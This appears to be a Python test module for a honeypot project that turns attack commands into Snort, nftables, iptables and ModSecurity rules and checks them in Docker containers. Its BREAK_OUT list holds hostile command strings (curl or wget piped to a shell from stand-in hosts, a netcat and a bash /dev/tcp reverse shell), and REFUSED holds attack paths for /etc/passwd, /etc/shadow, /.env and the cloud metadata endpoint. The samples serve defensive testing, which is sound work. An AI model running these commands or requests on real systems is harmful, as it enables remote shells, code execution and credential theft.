"""
Loads the generated rules into the real programs: Snort 3, nftables, iptables and ModSecurity.

The rules come from the six campaigns, from commands that try to break out of a rule, and from the
public attack tests. They go through RuleStore, the way a deployment writes them. ModSecurity then
gets real requests: four that must be refused and two that must pass.
"""
import re
import shutil
from pathlib import Path
from typing import Any, Dict, List

from backend.deception_engine import HoneypotSession
from backend.mitre_classifier import ActiveDefenseRuleSynthesizer, MITRESequenceProfiler, RuleStore
from backend.telemetry_sandbox.attack_botnet_simulator import ATTACK_CAMPAIGNS

from .hosts import docker

BREAK_OUT = [
    'curl "http://203.0.113.9/a b;c\\"d" | sh', "wget http://203.0.113.9/x'\"y;z|w -O- | sh", "curl http://[2001:db8::9]:8080/p.sh | bash",
    "curl -s https://evil.example/%3Cscript%3E?q=1&r=2 | bash", "wget http://bad-host.example:8443/dir/file.php?id=1' OR '1'='1", "nc 198.51.100.9 4444 -e /bin/sh",
    "bash -i >& /dev/tcp/203.0.113.50/443 0>&1", "curl http://xn--e1afmkfd.example/\\x90\\x90/a"]
REFUSED = ["/?file=/etc/passwd", "/?u=http://169.254.169.254/latest/meta-data/", "/?x=%2Fetc%2Fshadow", "/.env"]
ALLOWED = ["/", "/index.html?q=hello"]

NETWORK_CHECK = """
apk add -q --no-cache snort nftables iptables ip6tables
echo "snort-version $(snort -V 2>&1 | sed -n 's/.*Version \\([0-9.]*\\).*/\\1/p')"
echo "nft-version $(nft --version | sed 's/[^0-9]*\\([0-9.]*\\).*/\\1/')"
snort -c /etc/snort/snort.lua -T > /tmp/plain 2>&1
snort -c /etc/snort/snort.lua -R /rules/chameleonshell.rules -T > /tmp/snort 2>&1; echo "snort-exit $?"
echo "snort-rules $(( $(sed -n 's/.*total rules loaded: //p' /tmp/snort) - $(sed -n 's/.*total rules loaded: //p' /tmp/plain | grep . || echo 0) ))"
nft -f /rules/chameleonshell.nft; echo "nft-exit $?"
echo "nft-elements $(nft -j list table inet chameleonshell | tr ',' '\\n' | grep -c '"val"')"
sh -e /rules/iptables.sh; echo "iptables-exit $?"
echo "iptables-rules $(( $(iptables -S CHAMELEONSHELL | grep -c DROP) + $(ip6tables -S CHAMELEONSHELL | grep -c DROP) ))"
"""
WEB_CHECK = """
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq > /dev/null 2>&1; apt-get install -y -qq --no-install-recommends apache2 libapache2-mod-security2 curl > /dev/null 2>&1
echo "modsecurity-version $(dpkg-query -W -f='${Version}' libapache2-mod-security2)"
sed 's/^SecRuleEngine .*/SecRuleEngine On/' /etc/modsecurity/modsecurity.conf-recommended > /etc/modsecurity/modsecurity.conf
cp /rules/chameleonshell.conf /etc/modsecurity/zz-chameleonshell.conf
echo 'ServerName localhost' >> /etc/apache2/apache2.conf
apachectl configtest > /dev/null 2>&1; echo "modsecurity-exit $?"
apachectl start > /dev/null 2>&1; sleep 1
while read -r path; do echo "request $(curl -s -o /dev/null -w '%{http_code}' "http://localhost$path") $path"; done < /rules/requests
"""


def _write(folder: Path, scripts: List[Dict[str, Any]]) -> Dict[str, int]:
    shutil.rmtree(folder, ignore_errors=True)
    store, chains, setup, used = RuleStore(str(folder)), [], "", 0

    def add(session: HoneypotSession, profiler: MITRESequenceProfiler, command: str, address: str) -> None:
        nonlocal setup, used
        rules = ActiveDefenseRuleSynthesizer.synthesize_rules(profiler.classify_command(command, address), session.execute(command).indicators)
        store.add(rules)
        chains.extend(rules["iptables"].splitlines())
        setup, used = rules["setup"]["iptables"], used + bool(rules["rule_count"])

    commands = 0
    for key, campaign in ATTACK_CAMPAIGNS.items():
        session, profiler = HoneypotSession(key, campaign["attacker_ip"]), MITRESequenceProfiler()
        for command in campaign["commands"]:
            add(session, profiler, command, campaign["attacker_ip"])
            commands += 1
    for command in BREAK_OUT:
        add(HoneypotSession("break-out", "2001:db8::5"), MITRESequenceProfiler(), command, "2001:db8::5")
    for script in scripts:
        add(HoneypotSession(script["id"], "203.0.113.4", interactive=False), MITRESequenceProfiler(), script["command"], "203.0.113.4")
    (folder / "iptables.sh").write_text(setup + "\n".join(dict.fromkeys(chains)) + "\n", encoding="utf-8", newline="\n")
    (folder / "requests").write_text("\n".join(REFUSED + ALLOWED) + "\n", encoding="utf-8", newline="\n")
    (folder / "network.sh").write_text(NETWORK_CHECK, encoding="utf-8", newline="\n")
    (folder / "web.sh").write_text(WEB_CHECK, encoding="utf-8", newline="\n")
    return {"commands": commands + len(BREAK_OUT) + len(scripts), "commands_with_rules": used}


def check(folder: Path, scripts: List[Dict[str, Any]]) -> Dict[str, Any]:
    counts = _write(folder, scripts)
    mount = f"{folder.resolve()}:/rules:ro"
    answer = docker("run", "--rm", "--cap-add", "NET_ADMIN", "-v", mount, "alpine:latest", "sh", "/rules/network.sh") + "\n" + docker("run", "--rm", "-v", mount, "ubuntu:22.04", "bash", "/rules/web.sh")
    said = dict(re.findall(r"(?m)^((?:snort|nft|iptables|modsecurity)-\w+) (.*)$", answer))
    codes = {path: code for code, path in re.findall(r"(?m)^request (\d+) (.*)$", answer)}
    waf = len((folder / "chameleonshell.conf").read_text(encoding="utf-8").splitlines())
    return {**counts,
            "snort": {"version": said["snort-version"], "rules": int(said["snort-rules"]), "accepted": said["snort-exit"] == "0"},
            "nftables": {"version": said["nft-version"], "rules": int(said["nft-elements"]), "accepted": said["nft-exit"] == "0"},
            "iptables": {"rules": int(said["iptables-rules"]), "accepted": said["iptables-exit"] == "0"},
            "modsecurity": {"version": said["modsecurity-version"], "rules": waf, "accepted": said["modsecurity-exit"] == "0",
                            "attacks_refused": sum(codes[path] == "403" for path in REFUSED), "attacks": len(REFUSED), "requests_passed": sum(codes[path] == "200" for path in ALLOWED), "requests": len(ALLOWED)}}
